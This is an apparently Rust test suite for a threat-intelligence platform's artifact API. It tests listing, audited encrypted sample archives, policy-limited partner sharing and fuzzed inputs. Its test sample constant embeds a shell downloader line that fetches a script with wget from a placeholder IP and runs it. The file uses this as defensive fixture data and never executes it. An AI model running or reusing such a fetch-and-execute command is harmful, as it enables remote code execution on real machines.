//! Artifacts module: listing, the artifact page, encrypted archives (the only way sample bytes
//! leave), sharing with established partners (nothing sent by default), and arbitrary input.

use super::common;

use std::sync::Arc;

use bytes::Bytes;
use common::{Harness, Resp, START, relaxed};
use http::{Method, StatusCode};
use proptest::prelude::*;
use proptest::test_runner::{Config, TestRunner};
use rsh_api::modules::artifacts::zip::read_encrypted;
use rsh_api::modules::artifacts::{
    ArrivalKind, Artifact, ArtifactAnalysis, ArtifactCatalog, ArtifactFamily, ArtifactIndicator,
    Confidence, CtiSink, DetonationState, FamilyMethod, MemoryArtifactCatalog, MemoryCtiSink,
    MemorySampleVault, SampleVault, ShareDestination, ShareSettings, StoredArtifact, Tlp, Verdict,
};
use rsh_core::{Sha256Digest, Timestamp};
use serde_json::{Value, json};

/// The unique marker inside the sample; it must never appear in a response.
const MARKER: &str = "RSH-TEST-SAMPLE-7f3a9c";
const SAMPLE: &[u8] = b"#!/bin/sh\n# RSH-TEST-SAMPLE-7f3a9c\ncd /tmp && wget http://198.51.100.9/x.sh -O x.sh && sh x.sh\n";

fn at(secs: i64) -> Timestamp {
    Timestamp::from_unix_seconds(START as i64 + secs).unwrap()
}

fn artifact(sha: Sha256Digest, i: u64, family: Option<&str>, held: bool) -> StoredArtifact {
    let hex = sha.to_hex();
    StoredArtifact {
        artifact: Artifact {
            sha256: sha,
            sha1: hex[..40].to_owned(),
            md5: hex[..32].to_owned(),
            size: 100 + i,
            tlsh: None,
            file_type: if i.is_multiple_of(2) {
                "script:sh".into()
            } else {
                "elf".into()
            },
            mime: None,
            names: vec![format!("payload-{i}.bin")],
            family: family.map(str::to_owned),
            family_confidence: family.map(|_| Confidence::Medium),
            capabilities: vec!["downloader".into()],
            detonation: DetonationState::NotSubmitted,
            verdict: if i.is_multiple_of(3) {
                Some(Verdict::Malicious)
            } else {
                None
            },
            first_seen: at(i as i64 * 60),
            last_seen: at(i as i64 * 60 + 30),
            sightings: i + 1,
            decoys: vec![],
            source_ips: vec!["203.0.113.5".parse().unwrap()],
            channels: vec![ArrivalKind::FetchAttempt],
            tags: vec![],
            sample_held: held,
        },
        analysis: Some(ArtifactAnalysis {
            analyser: "rsh-malware 0.1.0".into(),
            rules_version: "test".into(),
            layers: vec![],
            indicators: vec![ArtifactIndicator {
                kind: "ipv4".into(),
                value: "198.51.100.9".into(),
                qualifier: None,
                count: 1,
            }],
            credentials: vec![],
            persistence: vec![],
            next_stages: vec![],
            capabilities: vec![],
            signatures: vec![],
            family: family.map(|f| ArtifactFamily {
                family: f.into(),
                method: FamilyMethod::Signature,
                confidence: Confidence::Medium,
                layer: 0,
                score: None,
                reason: "test rule".into(),
            }),
            findings: vec![],
            limits_hit: vec![],
        }),
        sandbox: None,
        recent_sightings: vec![],
    }
}

fn partner(allows_samples: bool) -> ShareDestination {
    ShareDestination {
        id: "partner-cert".into(),
        name: "Partner CERT".into(),
        kind: "misp".into(),
        approved_by: "user:ciso".into(),
        approved_at: at(-86_400),
        reference: "SHARE-2026-01".into(),
        allows_samples,
        max_tlp: Tlp::Amber,
    }
}

struct Fx {
    h: Harness,
    catalog: Arc<MemoryArtifactCatalog>,
    sample: Sha256Digest,
    unheld: Sha256Digest,
    sink: Option<Arc<MemoryCtiSink>>,
}

/// Twelve artifacts; the first is held in the vault.
async fn setup(settings: ShareSettings, with_sink: bool) -> Fx {
    let catalog = Arc::new(MemoryArtifactCatalog::new(1000));
    let vault = Arc::new(MemorySampleVault::new(1 << 20));
    let sample = vault.put(Bytes::from_static(SAMPLE)).unwrap();
    catalog
        .upsert(artifact(sample, 0, Some("loaderx"), true))
        .await
        .unwrap();
    let mut unheld = sample;
    for i in 1..12u64 {
        let sha = Sha256Digest::of(format!("other artifact {i}").as_bytes());
        let family = if i.is_multiple_of(4) {
            Some("loaderx")
        } else {
            Some("botnet-y")
        };
        catalog
            .upsert(artifact(sha, i, family, false))
            .await
            .unwrap();
        unheld = sha;
    }
    let sink = with_sink.then(|| Arc::new(MemoryCtiSink::default()));
    let (c, v, s) = (catalog.clone(), vault.clone(), sink.clone());
    let h = Harness::build(relaxed(), move |mut b| {
        b = b
            .with_port::<dyn ArtifactCatalog>(c)
            .with_port::<dyn SampleVault>(v)
            .with_port::<ShareSettings>(Arc::new(settings));
        if let Some(s) = s {
            b = b.with_port::<dyn CtiSink>(s);
        }
        b
    })
    .await;
    Fx {
        h,
        catalog,
        sample,
        unheld,
        sink,
    }
}

fn enc(q: &str) -> String {
    q.bytes()
        .map(|b| {
            if b.is_ascii_alphanumeric() || b"-_~".contains(&b) {
                (b as char).to_string()
            } else {
                format!("%{b:02X}")
            }
        })
        .collect()
}

fn no_sample(r: &Resp) {
    assert!(
        !r.text().contains(MARKER),
        "sample bytes in a response: {}",
        r.text()
    );
}

async fn share(h: &Harness, sha: &Sha256Digest, token: &str, etag: &str, body: Value) -> Resp {
    let path = format!("/api/v1/artifacts/{}/share", sha.to_hex());
    let headers: Vec<(&str, &str)> = if etag.is_empty() {
        vec![]
    } else {
        vec![("if-match", etag)]
    };
    h.call_with(Method::POST, &path, Some(token), Some(body), &headers)
        .await
}

#[tokio::test]
async fn list_filters_sorts_and_pages() {
    let Fx { h, .. } = setup(ShareSettings::default(), false).await;
    let c = h.contract();
    let viewer = h.token("vic", &["viewer"]);

    let r = h.get("/api/v1/artifacts", &viewer).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    c.check("listArtifacts", &r);
    no_sample(&r);
    let items = r.json["items"].as_array().unwrap();
    assert_eq!(items.len(), 12);
    // Default sort: most recent sighting first.
    assert!(items[0]["last_seen"].as_str().unwrap() > items[11]["last_seen"].as_str().unwrap());

    let r = h
        .get(
            &format!("/api/v1/artifacts?q={}", enc("family:loaderx")),
            &viewer,
        )
        .await;
    c.check("listArtifacts", &r);
    assert_eq!(r.json["items"].as_array().unwrap().len(), 3, "{}", r.text());
    let r = h
        .get(
            &format!(
                "/api/v1/artifacts?q={}",
                enc("verdict:malicious sample_held:false")
            ),
            &viewer,
        )
        .await;
    c.check("listArtifacts", &r);
    assert_eq!(r.json["items"].as_array().unwrap().len(), 3, "{}", r.text());

    // Pages of five by size, no duplicates, in order.
    let mut seen = Vec::new();
    let mut url = "/api/v1/artifacts?limit=5&sort=size".to_owned();
    loop {
        let r = h.get(&url, &viewer).await;
        assert_eq!(r.status, StatusCode::OK, "{}", r.text());
        c.check("listArtifacts", &r);
        for it in r.json["items"].as_array().unwrap() {
            seen.push(it["size"].as_u64().unwrap());
        }
        match r.json["next_cursor"].as_str() {
            Some(cur) => url = format!("/api/v1/artifacts?limit=5&sort=size&cursor={cur}"),
            None => break,
        }
    }
    assert_eq!(seen, (100..112).collect::<Vec<u64>>());

    for bad in [
        "sort=nosuch",
        "limit=0",
        "q=size%3Ax%3Ay%3Az(",
        "cursor=AAAA",
    ] {
        let r = h.get(&format!("/api/v1/artifacts?{bad}"), &viewer).await;
        assert_eq!(r.status, StatusCode::BAD_REQUEST, "{bad}: {}", r.text());
        c.check("listArtifacts", &r);
    }
    let r = h.call(Method::GET, "/api/v1/artifacts", None, None).await;
    assert_eq!(r.status, StatusCode::UNAUTHORIZED);
    c.check("listArtifacts", &r);
}

#[tokio::test]
async fn artifact_page_has_analysis_and_no_bytes() {
    let Fx { h, sample, .. } = setup(ShareSettings::default(), false).await;
    let c = h.contract();
    let viewer = h.token("vic", &["viewer"]);
    let r = h
        .get(&format!("/api/v1/artifacts/{}", sample.to_hex()), &viewer)
        .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    c.check("getArtifact", &r);
    no_sample(&r);
    assert_eq!(r.etag(), r.json["etag"].as_str().unwrap());
    assert_eq!(r.json["analysis"]["family"]["family"], "loaderx");
    assert_eq!(r.json["archives"], json!([]));

    let r = h
        .get(
            &format!("/api/v1/artifacts/{}", Sha256Digest::of(b"none").to_hex()),
            &viewer,
        )
        .await;
    assert_eq!(r.status, StatusCode::NOT_FOUND);
    c.check("getArtifact", &r);
    let r = h.get("/api/v1/artifacts/not-a-digest", &viewer).await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST);
    c.check("getArtifact", &r);
}

#[tokio::test]
async fn archives_are_encrypted_audited_and_the_only_way_out() {
    let Fx {
        h, sample, unheld, ..
    } = setup(ShareSettings::default(), false).await;
    let c = h.contract();
    let ann = h.token("ann", &["analyst"]);
    let aud = h.token("aud", &["auditor"]);
    let path = format!("/api/v1/artifacts/{}/archive", sample.to_hex());
    let reason = "Detonation in the offline lab for IR-2026-014";

    // Refused role: an auditor reads but may not download.
    let r = h.post(&path, &aud, json!({"reason": reason})).await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    c.check("createArtifactArchive", &r);

    // Validation.
    for body in [
        json!({}),
        json!({"reason": "short"}),
        json!({"reason": reason, "unknown": 1}),
        json!({"reason": reason, "password": ""}),
        json!({"reason": reason, "password": "pässword"}),
        json!({"reason": reason, "encryption": "aes256"}),
        json!({"reason": reason, "case_id": "x".repeat(200)}),
    ] {
        let r = h.post(&path, &ann, body.clone()).await;
        assert_eq!(r.code(), "validation_failed", "{body}: {}", r.text());
        c.check("createArtifactArchive", &r);
    }
    // Unknown artifact; artifact whose bytes the platform does not hold.
    let r = h
        .post(
            &format!(
                "/api/v1/artifacts/{}/archive",
                Sha256Digest::of(b"none").to_hex()
            ),
            &ann,
            json!({"reason": reason}),
        )
        .await;
    assert_eq!(r.status, StatusCode::NOT_FOUND);
    c.check("createArtifactArchive", &r);
    let r = h
        .post(
            &format!("/api/v1/artifacts/{}/archive", unheld.to_hex()),
            &ann,
            json!({"reason": reason}),
        )
        .await;
    assert_eq!(r.status, StatusCode::CONFLICT, "{}", r.text());
    c.check("createArtifactArchive", &r);

    // The audit log failing: nothing is built.
    h.audit.set_failing(true);
    let r = h.post(&path, &ann, json!({"reason": reason})).await;
    assert_eq!(r.status, StatusCode::SERVICE_UNAVAILABLE);
    assert_eq!(r.code(), "audit_unavailable");
    c.check("createArtifactArchive", &r);
    h.audit.set_failing(false);

    let r = h
        .post(
            &path,
            &ann,
            json!({"reason": reason, "case_id": "IR-2026-014"}),
        )
        .await;
    assert_eq!(r.status, StatusCode::ACCEPTED, "{}", r.text());
    c.check("createArtifactArchive", &r);
    no_sample(&r);
    assert_eq!(r.json["password"], "conventional");
    assert_eq!(r.json["encryption"], "zip_crypto");
    assert_eq!(r.json["requested_by"], "user:ann");
    let rec = h
        .audit
        .records()
        .into_iter()
        .rfind(|r| r.action == "createArtifactArchive" && r.outcome.as_str() == "success")
        .expect("archive audited");
    assert_eq!(rec.actor.id, "user:ann");
    let detail = serde_json::to_value(&rec).unwrap()["detail"].clone();
    assert_eq!(detail["reason"], reason);
    assert_eq!(detail["requested_by"], "user:ann");
    assert_eq!(detail["case_id"], "IR-2026-014");

    // Download through downloadObject: encrypted; decrypts to the sample.
    let href = r.json["href"].as_str().unwrap().to_owned();
    let d = h.get(&href, &ann).await;
    assert_eq!(d.status, StatusCode::OK);
    c.check("downloadObject", &d);
    assert!(!d.bytes.windows(SAMPLE.len()).any(|w| w == SAMPLE));
    no_sample(&d);
    let files =
        read_encrypted(&d.bytes, "infected").expect("decrypts with the conventional password");
    assert_eq!(
        files[0],
        (format!("{}.bin", sample.to_hex()), SAMPLE.to_vec())
    );
    let custody: Value = serde_json::from_slice(&files[1].1).unwrap();
    assert_eq!(custody["requested_by"], "user:ann");
    assert_eq!(custody["reason"], reason);

    // The raw sample is not in the object store.
    let raw = h
        .get(&format!("/api/v1/objects/{}", sample.to_hex()), &ann)
        .await;
    assert_eq!(
        raw.status,
        StatusCode::NOT_FOUND,
        "raw sample reachable: {}",
        raw.status
    );
    c.check("downloadObject", &raw);

    // A chosen password is used and never echoed.
    h.env.advance(std::time::Duration::from_secs(60));
    let r = h
        .post(
            &path,
            &ann,
            json!({"reason": reason, "password": "Correct-Horse-42"}),
        )
        .await;
    assert_eq!(r.status, StatusCode::ACCEPTED);
    c.check("createArtifactArchive", &r);
    assert!(!r.text().contains("Correct-Horse-42"));
    assert_eq!(r.json["password"], "custom");
    let d = h.get(r.json["href"].as_str().unwrap(), &ann).await;
    assert!(read_encrypted(&d.bytes, "infected").is_none());
    assert_eq!(
        read_encrypted(&d.bytes, "Correct-Horse-42").unwrap()[0].1,
        SAMPLE
    );
    assert!(
        h.audit.records().iter().all(|r| !serde_json::to_string(r)
            .unwrap()
            .contains("Correct-Horse-42")),
        "password in the audit log"
    );

    // The page lists both archives, newest first.
    let p = h
        .get(&format!("/api/v1/artifacts/{}", sample.to_hex()), &ann)
        .await;
    c.check("getArtifact", &p);
    assert_eq!(p.json["archives"].as_array().unwrap().len(), 2);
    assert_eq!(p.json["archives"][0]["password"], "custom");
}

#[tokio::test]
async fn sharing_needs_an_established_partner_and_sends_nothing_by_default() {
    let Fx { h, sample, .. } = setup(
        ShareSettings {
            destinations: vec![partner(false)],
        },
        false,
    )
    .await;
    let c = h.contract();
    let ann = h.token("ann", &["analyst"]);
    let vic = h.token("vic", &["viewer"]);
    let det = h.token("dee", &["detection"]);
    let tag = h
        .get(&format!("/api/v1/artifacts/{}", sample.to_hex()), &ann)
        .await
        .etag();
    let ok = json!({"destination": "partner-cert", "reason": "New loader family on the store network", "tlp": "amber"});

    for t in [&vic, &det] {
        let r = share(&h, &sample, t, &tag, ok.clone()).await;
        assert_eq!(r.status, StatusCode::FORBIDDEN, "{}", r.text());
        c.check("shareArtifact", &r);
    }
    let r = share(&h, &sample, &ann, "", ok.clone()).await;
    assert_eq!(r.status, StatusCode::PRECONDITION_REQUIRED);
    c.check("shareArtifact", &r);
    let r = share(&h, &sample, &ann, "\"artifact-stale\"", ok.clone()).await;
    assert_eq!(r.status, StatusCode::PRECONDITION_FAILED);
    c.check("shareArtifact", &r);

    for (body, code) in [
        (
            json!({"destination": "partner-cert", "reason": "short", "tlp": "amber"}),
            "validation_failed",
        ),
        (
            json!({"destination": "partner-cert", "reason": "New loader family", "tlp": "purple"}),
            "validation_failed",
        ),
        (
            json!({"destination": "partner-cert", "reason": "New loader family", "tlp": "amber", "x": 1}),
            "validation_failed",
        ),
        // Not an established partner, a marking above the partner's, samples to a partner
        // that takes none.
        (
            json!({"destination": "someone-else", "reason": "New loader family", "tlp": "amber"}),
            "policy_violation",
        ),
        (
            json!({"destination": "partner-cert", "reason": "New loader family", "tlp": "red"}),
            "policy_violation",
        ),
        (
            json!({"destination": "partner-cert", "reason": "New loader family", "tlp": "green", "include_sample": true}),
            "policy_violation",
        ),
    ] {
        let r = share(&h, &sample, &ann, &tag, body.clone()).await;
        assert_eq!(r.code(), code, "{body}: {}", r.text());
        c.check("shareArtifact", &r);
    }

    // Everything in order, but no CTI connector: refused as not configured, nothing sent.
    let before = h.audit.records().len();
    let r = share(&h, &sample, &ann, &tag, ok.clone()).await;
    assert_eq!(r.status, StatusCode::NOT_IMPLEMENTED, "{}", r.text());
    assert_eq!(r.code(), "not_configured");
    assert_eq!(r.json["capability"], "cti_sharing");
    assert!(r.text().contains("nothing was sent"));
    c.check("shareArtifact", &r);
    let new: Vec<_> = h.audit.records().into_iter().skip(before).collect();
    assert!(
        new.iter()
            .any(|r| r.action == "shareArtifact" && r.actor.id == "user:ann")
    );
    let p = h
        .get(&format!("/api/v1/artifacts/{}", sample.to_hex()), &ann)
        .await;
    assert_eq!(p.json["shares"], json!([]));
}

#[tokio::test]
async fn sharing_with_a_configured_sink_sends_encrypted_samples_only() {
    let Fx {
        h,
        catalog,
        sample,
        sink,
        ..
    } = setup(
        ShareSettings {
            destinations: vec![partner(true)],
        },
        true,
    )
    .await;
    let sink = sink.unwrap();
    let c = h.contract();
    let ivy = h.token("ivy", &["intel"]);
    let tag = h
        .get(&format!("/api/v1/artifacts/{}", sample.to_hex()), &ivy)
        .await
        .etag();
    let body = json!({"destination": "partner-cert", "reason": "New loader family on the store network",
                      "tlp": "green", "include_sample": true, "case_id": "IR-7"});
    let r = share(&h, &sample, &ivy, &tag, body.clone()).await;
    assert_eq!(r.status, StatusCode::ACCEPTED, "{}", r.text());
    c.check("shareArtifact", &r);
    no_sample(&r);
    assert_eq!(r.json["remote_reference"], "memory:1");
    let sent = sink.sent();
    assert_eq!(sent.len(), 1);
    let archive = sent[0].archive.clone().expect("sample sent as an archive");
    assert!(
        !archive.windows(SAMPLE.len()).any(|w| w == SAMPLE),
        "sample sent in the clear"
    );
    assert_eq!(read_encrypted(&archive, "infected").unwrap()[0].1, SAMPLE);
    assert_eq!(sent[0].indicators[0].value, "198.51.100.9");
    let rec = h
        .audit
        .records()
        .into_iter()
        .rfind(|r| r.action == "shareArtifact")
        .unwrap();
    assert_eq!(rec.outcome.as_str(), "success");
    let detail = serde_json::to_value(&rec).unwrap()["detail"].clone();
    assert_eq!(detail["destination"], "partner-cert");
    assert_eq!(detail["partner_reference"], "SHARE-2026-01");
    assert_eq!(detail["include_sample"], true);

    let p = h
        .get(&format!("/api/v1/artifacts/{}", sample.to_hex()), &ivy)
        .await;
    c.check("getArtifact", &p);
    assert_eq!(p.json["shares"][0]["destination"], "partner-cert");

    // The analysis changes: the entity tag the analyst saw no longer matches.
    let mut changed = catalog.get(&sample).await.unwrap().unwrap().value;
    changed.artifact.tags.push("reviewed".into());
    catalog.upsert(changed).await.unwrap();
    let r = share(&h, &sample, &ivy, &tag, body).await;
    assert_eq!(r.status, StatusCode::PRECONDITION_FAILED);
    c.check("shareArtifact", &r);
    assert_eq!(sink.sent().len(), 1);
}

/// The request examples of this module's operations match their schemas.
#[tokio::test]
async fn request_examples_match_their_schemas() {
    let h = Harness::with_config(relaxed()).await;
    let c = h.contract();
    let ops = ["createArtifactArchive", "shareArtifact"];
    let mut n = 0;
    for (_, item) in c.doc["paths"].as_object().unwrap() {
        for (_, op) in item.as_object().unwrap() {
            if !ops.iter().any(|o| op["operationId"] == *o) {
                continue;
            }
            let Some(m) = op["requestBody"]["content"].as_object() else {
                continue;
            };
            for (_, media) in m {
                if let (Some(ex), Some(s)) = (media.get("example"), media.get("schema")) {
                    let errs: Vec<String> = c
                        .validator(s)
                        .iter_errors(ex)
                        .map(|e| e.to_string())
                        .collect();
                    assert!(errs.is_empty(), "{}: {errs:?}", op["operationId"]);
                    n += 1;
                }
            }
        }
    }
    assert_eq!(n, 2);
}

fn json_value() -> impl Strategy<Value = Value> {
    let leaf = prop_oneof![
        Just(Value::Null),
        any::<bool>().prop_map(Value::Bool),
        any::<i64>().prop_map(|n| json!(n)),
        "\\PC{0,40}".prop_map(Value::String),
        Just(json!("partner-cert")),
        Just(json!("Detonation in the offline lab")),
        Just(json!("amber")),
    ];
    leaf.prop_recursive(3, 24, 6, |inner| {
        prop_oneof![
            proptest::collection::vec(inner.clone(), 0..4).prop_map(Value::Array),
            proptest::collection::btree_map(
                prop_oneof![
                    Just("reason".to_owned()),
                    Just("destination".to_owned()),
                    Just("tlp".to_owned()),
                    Just("include_sample".to_owned()),
                    Just("password".to_owned()),
                    Just("encryption".to_owned()),
                    Just("case_id".to_owned()),
                    "[a-z_]{1,12}",
                ],
                inner,
                0..5
            )
            .prop_map(|m| Value::Object(m.into_iter().collect())),
        ]
    })
}

#[test]
fn arbitrary_inputs_never_fail_inside_or_leak_samples() {
    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(2)
        .enable_all()
        .build()
        .unwrap();
    let fx = rt.block_on(setup(
        ShareSettings {
            destinations: vec![partner(true)],
        },
        true,
    ));
    let h = &fx.h;
    let c = h.contract();
    let tokens = [
        h.token("ann", &["analyst"]),
        h.token("vic", &["viewer"]),
        h.token("ivy", &["intel"]),
    ];
    let sample_hex = fx.sample.to_hex();
    let cases = std::env::var("PROPTEST_CASES")
        .ok()
        .and_then(|v| v.parse().ok())
        .unwrap_or(256);
    let mut runner = TestRunner::new(Config {
        cases,
        failure_persistence: None,
        ..Config::default()
    });
    let strategy = (
        0usize..5,
        prop_oneof![Just(sample_hex.clone()), "[0-9a-f]{64}", "\\PC{0,20}"],
        json_value(),
        "[a-z_.:\\- ]{0,30}",
        0usize..3,
        any::<bool>(),
    );
    let result = runner.run(&strategy, |(op, seg, body, q, who, with_etag)| {
        let seg_enc = enc(&seg);
        let token = &tokens[who];
        let r = rt.block_on(async {
            match op {
                0 => {
                    let r = h
                        .get(&format!("/api/v1/artifacts?q={}", enc(&q)), token)
                        .await;
                    ("listArtifacts", r)
                }
                1 => (
                    "getArtifact",
                    h.get(&format!("/api/v1/artifacts/{seg_enc}"), token).await,
                ),
                2 => (
                    "createArtifactArchive",
                    h.post(
                        &format!("/api/v1/artifacts/{seg_enc}/archive"),
                        token,
                        body.clone(),
                    )
                    .await,
                ),
                _ => {
                    let tag = if with_etag {
                        h.get(&format!("/api/v1/artifacts/{seg_enc}"), token)
                            .await
                            .etag()
                    } else {
                        "*".to_owned()
                    };
                    let path = format!("/api/v1/artifacts/{seg_enc}/share");
                    let r = h
                        .call_with(
                            Method::POST,
                            &path,
                            Some(token),
                            Some(body.clone()),
                            &[("if-match", &tag)],
                        )
                        .await;
                    ("shareArtifact", r)
                }
            }
        });
        let (op_id, r) = r;
        prop_assert!(
            r.status.as_u16() < 500,
            "{op_id} {}: {}",
            r.status,
            r.text()
        );
        prop_assert!(!r.text().contains(MARKER), "{op_id}: sample in a response");
        // An empty segment routes elsewhere (the collection or no route at all).
        if !seg.is_empty() || op == 0 {
            c.check(op_id, &r);
        }
        Ok(())
    });
    if let Err(e) = result {
        panic!("{e}");
    }
    // Whatever was sent went encrypted.
    for b in fx.sink.unwrap().sent() {
        if let Some(a) = b.archive {
            assert!(!a.windows(SAMPLE.len()).any(|w| w == SAMPLE));
        }
    }
}
